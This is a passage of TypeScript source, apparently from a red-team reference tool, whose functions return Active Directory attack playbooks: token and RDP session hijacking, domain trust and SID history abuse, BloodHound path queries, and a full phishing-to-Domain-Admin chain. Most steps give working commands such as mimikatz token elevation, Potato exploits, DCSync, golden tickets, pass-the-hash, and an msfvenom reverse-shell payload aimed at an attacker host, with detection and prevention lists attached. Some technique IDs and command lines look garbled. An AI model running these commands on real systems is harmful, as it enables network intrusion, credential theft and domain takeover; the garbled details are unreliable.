          "",
          "# Base64 encoded command (evade logging)",
          "$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('whoami'))",
          "powershell -enc $encoded",
          "",
          "# PSRemoting over SSH (newer versions)",
          "Enter-PSSession -HostName target -UserName admin -SSHTransport"
        ],
        tools: ["PowerShell", "PSSession", "WinRM"],
        indicators: [
          "Event ID 4103: PowerShell pipeline execution",
          "Event ID 4104: Script block logging (if enabled)",
          "WinRM HTTP/S requests",
          "Base64 encoded PowerShell commands",
          "PSRemoting session creation events"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 7045: New service installation (PSEXSVC pattern)",
      "Event ID 4624: Network logon with admin credentials (Type 3, 10)",
      "Event ID 4698: Scheduled task creation with suspicious Command argument",
      "Event ID 1 (Sysmon): Process creation with network command line",
      "Event ID 3 (Sysmon): Network connection to SMB (445), WinRM (5985/5986), RPC (135)",
      "Event ID 12/13/14 (Sysmon): Registry changes enabling remote services",
      "WMI Event Subscription creation (Event ID 5861)",
      "DCOM activation from unexpected source IPs",
      "Named pipe creation matching known tool patterns",
      "PowerShell script block logs showing encoded commands"
    ],
    preventionRecommendations: [
      "Disable WMI and WinRM on workstations where not required",
      "Require administrative approval for WinRM configuration",
      "Implement constrained language mode for PowerShell",
      "Enable PowerShell logging (Script Block, Module, Transcription)",
      "Restrict who can create scheduled tasks via GPO",
      "Implement LAPS for unique local admin passwords",
      "Segment networks to limit RPC/WMI reachability",
      "Enable Windows Firewall and block unnecessary RPC ports",
      "Monitor for DCOM activation from non-management systems",
      "Deploy EDR with behavioral detection for process chains",
      "Use Privileged Access Workstations for admin tasks",
      "Implement just-enough-access (JEA) for PowerShell remoting"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1021/",
      "https://attack.mitre.org/techniques/T1047/",
      "https://attack.mitre.org/techniques/T1053/005/",
      "https://docs.microsoft.com/en-us/powershell/scripting/learn/remoting/pssh-remoting?view=powershell-7.2"
    ]
  };
}

// ============================================================================
// SESSION HIJACKING MODULE
// ============================================================================

function generateSessionHijackResponse(targetInfo: any): AttackResponse {
  return {
    technique: "Session Hijacking",
    mitreId: ["T1539", "T1550.003", "T1134.001", "T1134.002"],
    severity: "critical",
    description: "Session hijacking involves taking over existing authenticated sessions or tokens to gain unauthorized access without valid credentials.",
    prerequisites: [
      "Local Administrator or SYSTEM access",
      "Existing active sessions to hijack",
      "Ability to inject code or manipulate tokens",
      "Debug privileges for token manipulation"
    ],
    steps: [
      {
        step: 1,
        name: "Token Impersonation",
        description: "Steal and impersonate access tokens from other logged-on users",
        commands: [
          "# Enumerate available tokens",
          "mimikatz # token::list",
          "",
          "# Impersonate specific token",
          "mimikatz # token:elevate /user:corp\\admin",
          "mimikatz # token:run /cmd",
          "",
          "# Token manipulation with Incognito (old but effective)",
          "incognito.exe list_tokens -u",
          "incognito.exe execute -c 'DOMAIN\\Admin' cmd.exe",
          "",
          "# Potato family attacks (local privilege escalation)",
          "JuicyPotato.exe -l 1337 -p cmd.exe -t * -c {guid}",
          "SweetPotato.exe -p cmd.exe",
          "PrintSpoofer.exe -i -c cmd.exe"
        ],
        tools: ["mimikatz", "Incognito", "JuicyPotato", "SweetPotato", "PrintSpoofer", "GodPotato"],
        indicators: [
          "Token duplication API calls from unusual processes",
          "Process creation with unexpected parent",
          "COM object instantiation for privilege escalation"
        ]
      },
      {
        step: 2,
        name: "Session Stealing",
        description: "Take over existing interactive sessions (RDP, console)",
        commands: [
          "# Enumerate logged on users",
          "qwinsta /server:target",
          "query user /server:target",
          "",
          "# Steal RDP session (requires System)",
          "# Method 1: tscon.exe (no password prompt)",
          "tscon.exe <SESSION_ID> /dest:<YOUR_SESSION>",
          "",
          "# Method 2: Create fake RDP service",
          "sc.exe create tsvc binpath= 'cmd.exe /k tscon <ID> /dest:rdp-tcp#<ID>'",
          "sc.exe start tsvc",
          "",
          "# Steal session remotely",
          "sess_hijack.py domain/user:pass@target <session_id>"
        ],
        tools: ["tscon", "qwinsta", "query", "RDP session scripts", "CrowdStrike RDP interceptor"],
        indicators: [
          "Event ID 21: Remote Desktop Services login (Local)",
          "tscon.exe execution by non-system accounts",
          "Session reconnect from different client name",
          "RDP session disconnection followed by immediate reconnection"
        ]
      },
      {
        step: 3,
        name: "RDP Session Hijacking",
        description: "Hijack active Remote Desktop Protocol sessions",
        commands: [
          "# Check for vulnerable RDP configurations",
          "reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server /v fDenyTSConnections",
          "",
          "# Enable RDP if disabled (stealthy method)",
          "reg add \\\\target\\HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server /v fDenyTSConnections /t REG_DWORD /d 0",
          "",
          "# Connect to disconnected session",
          "mstsc /v:target /admin",
          "",
          "# Use FreeRDP for scripting",
          "xfreerdp /v:target /u:admin /p:pass +auto-reconnect",
          "",
          "# Session gateway/hopping",
          "ssh -L 3389:internal-target:3389 jumpbox",
          "mstsc /v:localhost:3389"
        ],
        tools: ["mstsc", "xfreerdp", "rdesktop", "FreeRDP", "Crowdstrike RDP"],
        indicators: [
          "Multiple concurrent RDP sessions for same user",
          "RDP connections from unusual source IPs",
          "RDP to RDP hopping patterns",
          "Session ID reuse or transfer"
        ]
      },
      {
        step: 4,
        name: "Named Pipe Impersonation",
        description: "Abuse named pipes for token theft during RPC communication",
        commands: [
          "# Create malicious named pipe server",
          "// Pseudo-code for pipe server that captures tokens",
          "CreateNamedPipe('\\\\.\\pipe\\svcctl');",
          "ConnectNamedPipe();",
          "ImpersonateNamedPipeClient();",
          "",
          "# Example: Print Spooler abuse",
          "PrintSpoofer.exe -i -c cmd.exe",
          "",
          "# PetiPotato (named pipe + DCOM)",
          "PetiPotato.exe -c cmd.exe"
        ],
        tools: ["PrintSpoofer", "PetiPotato", "custom pipe servers"],
        indicators: [
          "Named pipe creation by non-service processes",
          "RPC connections to locally-created named pipes",
          "Spooler service interaction from user processes"
        ]
      },
      {
        step: 5,
        name: "Thread Impersonation",
        description: "Impersonate security context of threads in other processes",
        commands: [
          "# Open process token",
          "OpenProcessToken(process, TOKEN_ALL_ACCESS, &token);",
          "",
          "# Duplicate token for impersonation",
          "DuplicateToken(token, SecurityImpersonation, &dup_token);",
          "",
          "# Set thread token",
          "SetThreadToken(NULL, dup_token);",
          "",
          "# Execute with stolen identity",
          "CreateProcessWithTokenW(...)"
        ],
        tools: ["Custom executables", "Cobalt Strike token utilities", "Metasploit incognito"],
        indicators: [
          "Thread token manipulation API calls",
          "Process creation with duplicated tokens",
          "Cross-process token handles"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 4624: Logon Type 10 (Remote Interactive) anomalies",
      "Event ID 4624: Logon Type 5 (Service) followed by interactive actions",
      "Event ID 21: Local RDP session reconnect (tscon indicator)",
      "Event ID 22: Shell start notification (listener started)",
      "Event ID 23: Shell successful termination",
      "Event id 24: Session reconnect (different client name)",
      "Event ID 25: Reconnection failure (brute force indicator)",
      "Process creation: tscon.exe with arguments pointing to session IDs",
      "Named pipe creation patterns matching known exploitation tools",
      "Token duplication from low-privilege to high-privilege contexts"
    ],
    preventionRecommendations: [
      "Patch known privilege escalation vulnerabilities promptly",
      "Enable User Account Control (UAC) - don't run as admin routinely",
      "Restrict who can log on through RDP (via GPO)",
      "Enable Restricted Admin mode for RDP where possible",
      "Implement Network Level Authentication (NLA) for RDP",
      "Monitor and limit interactive logons to critical systems",
      "Disable unused services (Print Spooler if not needed)",
      "Apply vendor-specific mitigations (e.g., Microsoft CVE patches)",
      "Use Endpoint Detection with token manipulation detection",
      "Implement Privileged Access Workstations (PAWs)",
      "Enable Credential Guard to protect tokens from theft",
      "Limit service account privileges and exposure surface"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1539/",
      "https://attack.mitre.org/techniques/T1134/",
      "https://github.com/antonioCoco/RDPassSpray",
      "https://foxglovesecurity.com/2017/08/25/abusing-token-rights-on-windows/"
    ]
  };
}

// ============================================================================
// DOMAIN TRUST ABUSE MODULE
// ============================================================================

function generateDomainTrustResponse(): AttackResponse {
  return {
    technique: "Domain Trust Abuse",
    mitreId: ["T1482", "T1069.002", "T1644"],
    severity: "critical",
    description: "Domain trust abuse involves exploiting trust relationships between domains or forests to expand access beyond the initially compromised environment.",
    prerequisites: [
      "Compromised account in one domain",
      "Understanding of trust architecture",
      "Valid credentials with cross-trust access",
      "Mapping of trust relationships"
    ],
    steps: [
      {
        step: 1,
        name: "Trust Mapping",
        description: "Enumerate and map all domain/forest trust relationships",
        commands: [
          "# Using PowerView",
          "Get-DomainTrustMapping",
          "Get-DomainTrust | FL Source, Target, TrustType, TrustDirection, Transitive",
          "",
          "# Using .NET classes",
          "[System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest().GetAllTrustRelationships()",
          "",
          "# Using ldapsearch",
          "ldapsearch -x -H ldap://dc01 -b '' -s base '(objectclass=*)' trustedDomain",
          "",
          "# Native tools",
          "nltest /domain_trusts /all_trusts /v:/netdom trust /domain:corp.local",
          "",
          "# Powerview forest mapping",
          "Get-ForestDomain | Get-DomainTrust | Export-Csv trusts.csv"
        ],
        tools: ["PowerView", "ldapsearch", "nltest", "netdom", "ADSI Explorer", "BloodHound"],
        indicators: [
          "Extensive trust relationship queries",
          "Enumeration of foreign security principals",
          "Cross-domain LDAP queries from unusual sources"
        ]
      },
      {
        step: 2,
        name: "Cross-Forest Trust Abuse",
        description: "Exploit forest-level trust for inter-forest lateral movement",
        commands: [
          "# Identify trust type and direction",
          "# Two-way transitive (forest trust) - most dangerous",
          "# One-way external (selective authentication)",
          "",
          "# If selective authentication - identify allowed systems",
          "Get-DomainComputer -AllowedToAct | Select Name",
          "Get-DomainOU -AllowedToAct | Select Name",
          "",
          "# Request cross-forest TGT",
          "Rubeus.exe asktgt /domain:trusted.corp /user:crossuser /password:pass /trust:corp.local /ptt",
          "",
          "# Cross-forest golden ticket (if KRBTGT compromised)",
          "kerberos::golden /user:admin /domain:trusted.corp /sid:trusted-sid /krbtgt:trusted-krbtgt /sids:corp-sid-519 /ptt"
        ],
        tools: ["Rubeus", "mimikatz", "PowerView", "Impacket"],
        indicators: [
          "Cross-forest TGT requests",
          "Foreign SIDs in authorization tickets",
          "Inter-domain authentication anomalies"
        ]
      },
      {
        step: 3,
        name: "SID History Abuse",
        description: "Abuse SID History attribute for inter-trust privilege escalation",
        commands: [
          "# Identify accounts with interesting SID history",
          "Get-DomainUser -SIDHistory | Select Name, SIDHistory",
          "",
          "# Forge SID history (if we can modify attributes)",
          "# Add Enterprise Admins SID to our SIDHistory",
          "Set-DomainUser -Identity user -SIDHistory 'S-1-5-21-x-519'",
          "",
          "# After adding SID history, access trusted domain",
          "ls \\\\dc02.trusted.corp\\admin$",
          "",
          "# Mimikatz golden ticket with SID history",
          "kerberos::golden /user:attacker /domain:corp.local /sid:corp-sid /sids:trusted-sid-519 /krbtgt:hash /ptt"
        ],
        tools: ["mimikatz", "PowerView", "Active Directory PowerShell", "LDAP modify"],
        indicators: [
          "Modification of SIDHistory attribute (Event 5136)",
          "Accounts gaining SIDHistory they shouldn't have",
          "Cross-domain access using SIDHistory privileges"
        ]
      },
      {
        step: 4,
        name: "ForeignSecurityPrincipal Manipulation",
        description: "Manipulate foreign security principals in trust relationships",
        commands: [
          "# Enumerate ForeignSecurityPrincipals",
          "Get-DomainForeignSecurityPrincipal | Select Name, ObjectClass",
          "",
          "# Map FSP to source principal",
          "([byte[]]($fsp.Name.Split('-')) | ForEach-Object '{0:X2}' -f $_) -join ':'",
          "",
          "# Add foreign group membership",
          "Add-DomainGroupMember -Identity 'Enterprise Admins' -Members 'CORP\\Attacker'",
          "",
          "# Abusing MSSQL linked servers across trusts",
          "SELECT * FROM OPENDATASOURCE('SQLOLEDB','Data Source=trusted-sql;Integrated Security=SSPI').master.sys.server_principals"
        ],
        tools: ["PowerView", "SQL Server Management Studio", "ldapmodify", "ADSI Edit"],
        indicators: [
          "Changes to ForeignSecurityPrincipal container",
          "Cross-domain group membership changes",
          "Unusual SQL linked server queries"
        ]
      },
      {
        step: 5,
        name: "Trust Ticket Manipulation",
        description: "Forge or manipulate inter-realm trust tickets",
        commands: [
          "# Inter-realm TGT (inter-realm trust key required)",
          "mimikatz # lsadump::trust /patch",
          "mimikatz # lsadump::lsa /inject /name:trusted.corp",
          "",
          "# Forge inter-realm trust ticket",
          "kerberos::golden /user:admin /domain:corp.local /sid:corp-sid /rc4:trust-key /service:krbtgt/trusted.corp /target:trusted.corp /targetnetbios:TRUSTED /ptt",
          "",
          "# Query trust authentication info",
          "nltest /server:dc01 /domain_trusts /all_trusts /v /Direct"
        ],
        tools: ["mimikatz", "Rubeus", "nltest", "LsaDump"],
        indicators: [
          "Inter-realm TGT requests with unusual properties",
          "Trust key extraction attempts",
          "Cross-realm authentication failures"
        ]
      }
    ],
    detectionSignatures: [
      "Event ID 5136: Directory Service Changes (monitor SIDHistory modifications)",
      "Event ID 4768/4769: Cross-domain Kerberos ticket requests",
      "Event ID 4765: TGT validation failure (possible forgery attempt)",
      "Event ID 4897: Cross-forest resolution of security identifiers",
      "Event ID 4898: Selection of full forest mode",
      "LDAP modifications to ForeignSecurityPrincipals container",
      "Trust account password changes (should be rare)",
      "Authentication using inter-realm trust tickets",
      "SID Filtering bypass attempts",
      "Unusual DCR (Data Collection Rule) patterns across trusts"
    ],
    preventionRecommendations: [
      "Implement SID Filtering on all external trusts (enabled by default)",
      "Use Selective Authentication for external trusts (require explicit approval)",
      "Implement Protected Users group for sensitive accounts",
      "Monitor trust account password changes",
      "Limit trust relationships to absolute minimum necessary",
      "Implement PAM (Privileged Access Management) for cross-domain admin",
      "Deploy cross-forest audit collection (forward events between forests)",
      "Regularly review ForeignSecurityPrincipal memberships",
      "Implement tiered administration (Tier 0, 1, 2 isolation)",
      "Use Azure AD Connect with restricted credentials",
      "Consider removing legacy trusts during migration projects"
    ],
    references: [
      "https://attack.mitre.org/techniques/T1482/",
      "https://adsecurity.org/?p=2716",
      "https://shenaniganslabs.io/2019/01/28/WineX.html",
      "https://docs.microsoft.com/en-us/troubleshoot/windows-server/identity/security-identifiers-in-trusts"
    ]
  };
}

// ============================================================================
// BLOODHOUND DATA MODULE
// ============================================================================

function generateBloodhoundPathsResponse(): AttackResponse {
  return {
    technique: "BloodHound Path Analysis",
    mitreId: ["T1087.002", "T1069.002", "T1482", "T1021.002"],
    severity: "high",
    description: "BloodHound uses graph theory to identify attack paths in Active Directory, revealing shortest paths to Domain Admin and identifying misconfigurations that enable privilege escalation.",
    prerequisites: [
      "Valid domain credentials (any user works for basic collection)",
      "BloodHound collector (SharpHound, AzureHound, or BH)",
      "BloodHound GUI or CLI for analysis",
      "Neo4j database for data storage"
    ],
    steps: [
      {
        step: 1,
        name: "Data Collection",
        description: "Collect Active Directory data for BloodHound analysis",
        commands: [
          "# SharpHound (current standard)",
          "SharpHound.exe --CollectionMethods All --ExcludeDCMC --outputdirectory C:\\temp",
          "",
          "# Specific collection methods",
          "SharpHound.exe --CollectionMethods Session,ACL,Trusts,ObjectProps,Group,LocalGroup,SPNTargets",
          "",
          "# Stealthier collection (lower detection)",
          "SharpHound.exe --CollectionMethods Default --Stealth --Jitter 20",
          "",
          "# AzureHound for hybrid environments",
          "AzureHound.exe -t tenant.onmicrosoft.com -o azure.json",
          "",
          "# BloodHound Python (newer version)",
          "bloodhound-python -d corp.local -u user -p pass -ns dc01 --collectionmethods Session,Trusts,Acl,Group,LocalAdmin,LoggedOn,ObjectProps,SPN,Container"
        ],
        tools: ["SharpHound", "AzureHound", "bloodhound-python", "Pinchy"],
        indicators: [
          "Large number of LDAP queries in short timeframe",
          "SAM-R and LDAP enumeration from unusual hosts",
          "NetSessionEnum API calls to multiple computers"
        ]
      },
      {
        step: 2,
        name: "ACL Abuse Path Identification",
        description: "Identify misconfigured ACLs that enable privilege escalation",
        commands: [
          "# Find objects with GenericAll on high-value targets",
          "# In BloodHound: Node Info -> ACLs -> Analyze",
          "",
          "# PowerView equivalents",
          "Get-DomainObjectAcl -ResolveGUIDs | Where {$_.ObjectTypeName -eq 'Domain'}",
          "",
          "# Find WriteDACL, WriteOwner, GenericAll, WriteProperty",
          "Get-DomainUser -AdminCount | Get-ObjectAcl | Where {$_.ActiveDirectoryRights -match 'GenericAll|Write'}",
          "",
          "# Find ForceChangePassword rights",
          "Get-DomainUser -Identity target_user | Get-ObjectAcl | Where {$_.ActiveDirectoryRights -like '*Change Password*'}"
        ],
        tools: ["BloodHound GUI", "PowerView", "Cypher queries", "BloodHound CLI"],
        indicators: [
          "N/A - Analysis is typically done offline"
        ]
      },
      {
        step: 3,
        name: "Shortest Path to Domain Admin",
        description: "Find quickest route from current position to Domain Admin equivalence",
        commands: [
          "# BloodHound Cypher query for shortest path",
          "MATCH path = shortestPath((u:User {name:'CORP\\USER'})-[*1..]->(g:Group {name:'DOMAIN ADMINS@CORP.LOCAL'})) RETURN path",
          "",
          "# Find all attack paths",
          "MATCH (u:User {name:'CORP\\USER'}), p=(u)-[r*1..]->(g:Group {name:'DOMAIN ADMINS@CORP.LOCAL'}) RETURN p",
          "",
          "# Paths from compromised computer",
          "MATCH (c:Computer {name:'WORKSTATION.CORP.LOCAL'}), p=(c)-[r*1..]->(g:Group {name:'DOMAIN ADMINS@CORP.LOCAL'}) RETURN p",
          "",
          "# BloodHound GUI: Shortest Path to Domain Admin feature"
        ],
        tools: ["BloodHound GUI", "Neo4j Browser", "BloodHound CLI"],
        indicators: [
          "N/A - Analysis activity"
        ]
      },
      {
        step: 4,
        name: "DCSync Rights Identification",
        description: "Identify principals with DCSync replication permissions",
        commands: [
          "# BloodHound query for DCSync rights",
          "MATCH (n)-[:MemberOf*1..]->(g:Group) WHERE g.objectid ENDS WITH '-516' OR g.objectid ENDS WITH '-519' OR g.objectid ENDS WITH '-512' MATCH p=(n)-[:DCSync]->(d:Domain) RETURN p",
          "",
          "# PowerView: Find DCSync rights",
          "Get-DomainObjectAcl -ResolveGUIDs -SearchBase 'DC=corp,DC=local' | Where {$_.ObjectTypeName -eq 'Domain'} | Where {$_.ActiveDirectoryRights -match 'Replication'}",
          "",
          "# Check specific replication rights",
          "# DS-Replication-Get-Changes (1131f6aa-9c07-11d1-f79f-00c04fc2dcd2)",
          "# DS-Replication-Get-Changes-All (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)",
          "# DS-Replication-Get-Changes-In-Filtered-Set (89e95b76-444d-4c62-991a-0facbeda640c)"
        ],
        tools: ["BloodHound", "PowerView", "ADSI Edit", "pingcastle"],
        indicators: [
          "N/A - Read-only analysis"
        ]
      },
      {
        step: 5,
        name: "AdminSDHolder Abuse",
        description: "Identify and exploit AdminSDHolder misconfigurations",
        commands: [
          "# Query AdminSDHolder ACLs in BloodHound",
          "MATCH (n)-[:MemberOf*1..]->(g:Group) WHERE g.highvalue=true MATCH p=(n)-[:AllExtendedRights|AddMember|ForceChangePassword|GenericAll|WriteDACL|WriteOwner|Owns|WriteSPN|ReadLAPSPassword|ReadGMSAPassword]->(m:Domain {name:'CORP.LOCAL'}) RETURN p",
          "",
          "# PowerView: Check AdminSDHolder",
          "Get-ObjectAcl -ResolveGUIDs -DistinguishedName 'CN=AdminSDHolder,CN=System,DC=corp,DC=local'",
          "",
          "# Find protected groups",
          "Get-DomainUser -AdminCount | Select Name",
          "",
          "# Exploit: Add user to AdminSDHolder ACL",
          "$sd = New-Object System.Security.AccessRule.RawSecurityDescriptor('O:BAG:DUD:(A;;GA;;;SID_OF_USER)')",
          "$sd | Set-ADSecurityDescriptor -Target 'CN=AdminSDHolder,CN=System,DC=corp,DC=local'"
        ],
        tools: ["BloodHound", "PowerView", "ActiveDirectory module", "ADSI Edit"],
        indicators: [
          "Event ID 5136: Modifications to AdminSDHolder container",
          "New ACEs appearing in AdminSDHolder SD",
          "Protected Groups membership changes"
        ]
      }
    ],
    detectionSignatures: [
      "SharpHound execution signatures (PowerShell class usage)",
      "LDAP queries with specific attribute filters ( BloodHound pattern)",
      "SAM-R enumeration from non-domain controllers",
      "NetSessionEnum rapid succession calls",
      "Modifications to AdminSDHolder container (Event 5136)",
      "Delegation changes on sensitive OUs",
      "New ACEs granting dangerous rights on high-value targets",
      "Changes to protected group membership",
      "DS-Replication rights assignment changes"
    ],
    preventionRecommendations: [
      "Regularly analyze BloodHound data to find and remediate attack paths",
      "Implement strict delegation controls (constrained/based)",
      "Review and minimize AdminSDHolder inheritance",
      "Remove unnecessary ACLs on Domain object",
      "Implement Tiered Administration (Zero Trust model)",
      "Monitor for SharpHound/Recon activity (baseline normal LDAP patterns)",
      "Use Privileged Access Workstations for Tier 0 access",
      "Implement Just-In-Time (JIT) access for privileged roles",
      "Regularly audit DCSync rights (should be very limited)",
      "Deploy honeypot accounts with attractive-looking permissions",
      "Enable Advanced Audit Policy for directory service changes"
    ],
    references: [
      "https://bloodhound.readthedocs.io/",
      "https://github.com/BloodHoundAD/BloodHound",
      "https://github.com/BloodHoundAD/SharpHound",
      "https://www.harmj0y.net/blog/redteaming/from-zero-to-domain-admin/"
    ]
  };
}

// ============================================================================
// MITRE ATT&CK MAPPING
// ============================================================================

function getMitreTechniques() {
  return {
    "lateralMovement": [
      {
        "techniqueId": "T1021",
        "name": "Remote Services",
        "description": "Remote services such as SMB, RDP, SSH, and WinRM can be used for lateral movement.",
        "subtechniques": {
          "T1021.001": "Remote Desktop Protocol",
          "T1021.002": "SMB/Windows Admin Shares",
          "T1021.003": "Distributed Component Object Model",
          "T1021.004": "Remote Execution Protocol",
          "T1021.005": "VNC",
          "T1021.006": "Windows Remote Management"
        }
      },
      {
        "techniqueId": "T1550",
        "name": "Use Alternate Authentication Material",
        "description": "Compromise credentials or credential material to use alternative authentication methods.",
        "subtechniques": {
          "T1550.001": "Application Access Token",
          "T1550.002": "Pass the Hash",
          "T1550.003": "Pass the Ticket",
          "T1550.004": "Web Session Cookie",
          "T1550.005": "Re-use of Session Ticket",
          "T1550.006": "Private Key",
          "T1550.007": "Device Physical Token"
        }
      },
      {
        "techniqueId": "T1558",
        "name": "Steal or Forge Kerberos Tickets",
        "description": "Steal Kerberos tickets to enable lateral movement or forge tickets for persistence.",
        "subtechniques": {
          "T1558.001": "Golden Ticket",
          "T1558.002": "Silver Ticket",
          "T1558.003": "Kerberoasting",
          "T1558.004": "AS-REP Roasting",
          "T1558.005": "Shadow Credentials"
        }
      },
      {
        "techniqueId": "T1078",
        "name": "Valid Accounts",
        "description": "Obtain and use legitimate credentials for existing accounts.",
        "subtechniques": {
          "T1078.001": "Default Accounts",
          "T1078.002": "Domain Accounts",
          "T1078.003": "Local Accounts",
          "T1078.004": "Cloud Accounts"
        }
      },
      {
        "techniqueId": "T1047",
        "name": "Windows Management Instrumentation",
        "description": "Abuse WMI to execute commands, harvest information, or establish persistence."
      },
      {
        "techniqueId": "T1053",
        "name": "Scheduled Task/Job",
        "description": "Abuse scheduling mechanisms for execution or persistence.",
        "subtechniques": {
          "T1053.005": "Scheduled Task"
        }
      },
      {
        "techniqueId": "T1569.002",
        "name": "Execution through Tool",
        "description": "Execute code through legitimate software tools."
      },
      {
        "techniqueId": "T1539",
        "name": "Session Hijacking",
        "description": "Take over existing sessions to gain unauthorized access."
      },
      {
        "techniqueId": "T1134",
        "name": "Access Token Manipulation",
        "description": "Manipulate Windows access tokens to escalate privileges or bypass controls.",
        "subtechniques": {
          "T1134.001": "Token Impersonation/Theft",
          "T1134.002": "Create Process with Token",
          "T1134.003": "Make and Impersonate Token",
          "T1134.004": "Parent PID Spoofing",
          "T1134.005": "SID-History Injection"
        }
      },
      {
        "techniqueId": "T1003",
        "name": "OS Credential Dumping",
        "description": "Attempt to dump credentials stored in the operating system.",
        "subtechniques": {
          "T1003.001": "LSASS Memory",
          "T1003.002": "Security Account Manager",
          "T1003.003": "NTDS",
          "T1003.004": "LSA Secrets",
          "T1003.005": "Cached Domain Credentials",
          "T1003.006": "DCSync",
          "T1003.007": "DPAPI",
          "T1003.008": "/etc/passwd and /etc/shadow"
        }
      },
      {
        "techniqueId": "T1087",
        "name": "Account Discovery",
        "description": "Enumerate local or domain accounts to aid in further targeting.",
        "subtechniques": {
          "T1087.001": "Local Account",
          "T1087.002": "Domain Account",
          "T1087.003": "Email Account",
          "T1087.004": "Cloud Account"
        }
      },
      {
        "techniqueId": "T1482",
        "name": "Domain Trust Discovery",
        "description": "Enumerate domain trusts to understand the environment."
      },
      {
        "techniqueId": "T1069",
        "name": "Permission Groups Discovery",
        "description": "Identify group memberships and permission levels.",
        "subtechniques": {
          "T1069.001": "Domain Groups",
          "T1069.002": "Domain Trusts"
        }
      },
      {
        "techniqueId": "T1528",
        "name": "Steal Application Access Token",
        "description": "Steal application access tokens for SSO applications."
      },
      {
        "techniqueId": "T1548",
        "name": "Abuse Elevation Control Mechanism",
        "description": "Abuse elevation control mechanisms to elevate privileges.",
        "subtechniques": {
          "T1548.001": "Bypass User Account Control",
          "T1548.002": "Bypass UAC using methods"
        }
      },
      {
        "techniqueId": "T1574",
        "name": "Hijack Execution Flow",
        "description": "Hijack execution flow to execute arbitrary code.",
        "subtechniques": {
          "T1574.001": "DLL Search Order Hijacking",
          "T1574.002": "DLL Side-Loading",
          "T1574.008": "Path Interception by PATH Environment Variable",
          "T1574.010": "Services File Permissions Weakness",
          "T1574.011": "Services Registry Permissions Weakness"
        }
      },
      {
        techniqueId: "T1644",
        name: "Cross-OS Credential Theft",
        description: "Steal credentials usable across operating systems."
      }
    ],
    "credentialAccess": [
      {
        "techniqueId": "T1552",
        "name": "Unsecured Credentials",
        "description": "Find unsecured credentials in various locations."
      },
      {
        "techniqueId": "T1557",
        "name": "Adversary-in-the-Middle",
        "description": "Position to intercept network communications."
      }
    ],
    "defenseEvasion": [
      {
        "techniqueId": "T1140",
        "name": "Deobfuscate/Decode Files or Information",
        "description": "Deobfuscate files or information to hide artifacts."
      },
      {
        "techniqueId": "T1218",
        "name": "Signed Binary Proxy Execution",
        "description": "Abuse signed binaries to proxy execution."
      },
      {
        "techniqueId": "T1036",
        "name": "Masquerading",
        "description": "Manipulate artifacts to evade detection."
      }
    ]
  };
}

// ============================================================================
// FULL CHAIN SIMULATION
// ============================================================================

function generateFullChainSimulation(config: any): {
  scenario: string;
  totalSteps: number;
  estimatedTime: string;
  chain: FullChainStep[];
  mitigationSummary: string[];
} {
  const scenarios = {
    "initial-compromise-to-da": {
      name: "Initial Compromise to Domain Admin",
      steps: [
        {
          phase: "Initial Access",
          technique: "Phishing / Drive-by",
          target: "Workstation (WS01)",
          description: "Gain initial foothold via spear-phishing attachment or watering hole attack",
          command: "python3 -m http.server 80 --directory payloads/",
          mitreId: "T1566.001"
        },
        {
          phase: "Execution",
          technique: "Macro Execution",
          target: "Workstation (WS01)",
          description: "Execute payload via Office macro or HTA application",
          command: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=attacker LPORT=4444 -f vba",
          mitreId: "T1204.002"
        },
        {
          phase: "Credential Access",
          technique: "LSASS Dumping",
          target: "Workstation (WS01)",
          description: "Dump LSASS memory to extract user credentials/hash",
          command: "mimikatz # privilege::debug && sekurlsa::logonpasswords",
          mitreId: "T1003.001"
        },
        {
          phase: "Discovery",
          technique: "Network Enumeration",
          target: "Internal Network",
          description: "Enumerate domain structure, identify high-value targets",
          command: "SharpHound.exe --CollectionMethods All",
          mitreId: "T1018, T1087.002"
        },
        {
          phase: "Lateral Movement",
          technique: "Pass-the-Hash",
          target: "Server (SRV01)",
          description: "Use extracted NTLM hash to move laterally to file server",
          command: "psexec.py -hashes :ntlmhash CORP/user@srv01.corp.local",
          mitreId: "T1550.002"
        },
        {
          phase: "Credential Access",
          technique: "DPAPI Extraction",
          target: "Server (SRV01)",
          description: "Extract DPAPI master keys to decrypt additional secrets",
          command: "mimikatz # crypto::system /save:C:\\keys\\",
          mitreId: "T1003.007"
        },
        {
          phase: "Lateral Movement",
          technique: "Kerberoasting",
          target: "SQL Server (SQL01)",
          description: "Request and crack Kerberos service tickets for SQL service account",
          command: "Rubeus.exe kerberoast /outfile:hashes.txt && hashcat -m 13100 hashes.txt wordlist.txt",
          mitreId: "T1558.003"
        },
        {
          phase: "Privilege Escalation",
          technique: "Token Impersonation",
          target: "SQL Server (SQL01)",
          description: "Impersonate higher-privileged token found on SQL server",
          command: "mimikatz # token::elevate /user:CORP\\sqladmin",
          mitreId: "T1134.001"
        },
        {
          phase: "Lateral Movement",
          technique: "Pass-the-Ticket",
          target: "Domain Controller (DC01)",
          description: "Use forged or stolen Kerberos ticket to access DC",
          command: "Rubeus.exe asktgt /domain:corp.local /user:sqladmin /password:cracked /ptt",
          mitreId: "T1550.003"
        },
        {
          phase: "Credential Access",
          technique: "DCSync",
          target: "Domain Controller (DC01)",
          description: "Replicate domain credentials including KRBTGT hash",
          command: "mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt",
          mitreId: "T1003.006"
        },
        {
          phase: "Persistence",
          technique: "Golden Ticket",
          target: "Entire Domain",
          description: "Create Golden Ticket for persistent Domain Admin access",
          command: "kerberos::golden /user:attacker /domain:corp.local /sid:domain-sid /krbtgt:hash /groups:512 /id:500 /ptt",
          mitreId: "T1558.001"
        },
        {
          phase: "Objective Complete",
          technique: "Domain Dominance",
          target: "Domain (CORP.LOCAL)",
          description: "Achieve complete domain compromise with persistent access",
          command: "psexec.py CORP.local/attacker@dc01 -k -no-pass",
          mitreId: "T1078.002"
        }
      ]
    }
  };

  const selectedScenario = scenarios["initial-compromise-to-da"];

  return {
    scenario: selectedScenario.name,
    totalSteps: selectedScenario.steps.length,
    estimatedTime: "2-8 hours (depending on defenses)",
    chain: selectedScenario.steps,
    mitigationSummary: [
